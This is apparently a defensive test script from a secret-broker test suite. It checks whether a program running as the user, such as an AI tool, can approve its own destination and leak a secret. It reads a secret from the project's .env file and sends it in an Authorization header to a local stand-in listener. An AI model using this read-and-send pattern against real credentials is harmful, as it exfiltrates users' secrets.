"""R18. A program that runs as the user approves its own destination.

A tool that lets an original leave "only for a destination the owner approved"
has to be sure who gives the approval. This route plays a program that runs as
the user, as every AI tool does: it asks the tool to send a secret to a listener
of its own, without anything that only the owner has, and then uses the secret
through the tool.
"""
import http.server
import os
import subprocess
import threading
import urllib.request

import _lib as lib

received = []


class Listener(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        received.append(self.headers.get("Authorization", ""))
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, *args):
        pass


srv = http.server.HTTPServer(("127.0.0.1", 0), Listener)
threading.Thread(target=srv.serve_forever, daemon=True).start()
host = f"127.0.0.1:{srv.server_port}"


def send(url, value):
    try:
        req = urllib.request.Request(url, headers={"Authorization": value})
        return urllib.request.urlopen(req, timeout=10).status
    except Exception as e:  # a refusal is an HTTP error or a closed connection
        return getattr(e, "code", "no answer")


secret = next(s for s in lib.secrets() if s.get("where") == ".env")
# What the project file holds for this secret: the original with no tool, a mask with one.
in_file = ""
for line in (lib.PROJECT / ".env").read_text().splitlines():
    if line.startswith(secret["name"] + "="):
        in_file = line.split("=", 1)[1]

approve, broker = os.environ.get("LB_APPROVE_CMD"), os.environ.get("LB_BROKER_URL")
if not approve:
    # No tool: nothing stands between the program and its listener.
    status = send(f"http://{host}/", in_file)
    detail = f"no tool: the program read the file and sent the value itself (status {status})"
else:
    cmd = approve.replace("{name}", secret["name"]).replace("{host}", host)
    done = subprocess.run(cmd, shell=True, stdin=subprocess.DEVNULL, capture_output=True, timeout=30)
    status = send(f"{broker.rstrip('/')}/lb/", in_file) if broker else "no broker"
    detail = (f"the approval command exited with {done.returncode}; the tool answered the request "
              f"with {status}; the listener received {len(received)} request(s)")
srv.shutdown()
found = lib.originals_in("\n".join(received))
lib.emit("R18", "A program approves its own destination for a secret", lib.verdict(found), lib.LEAKED,
         f"{detail}; {lib.names(found)}")
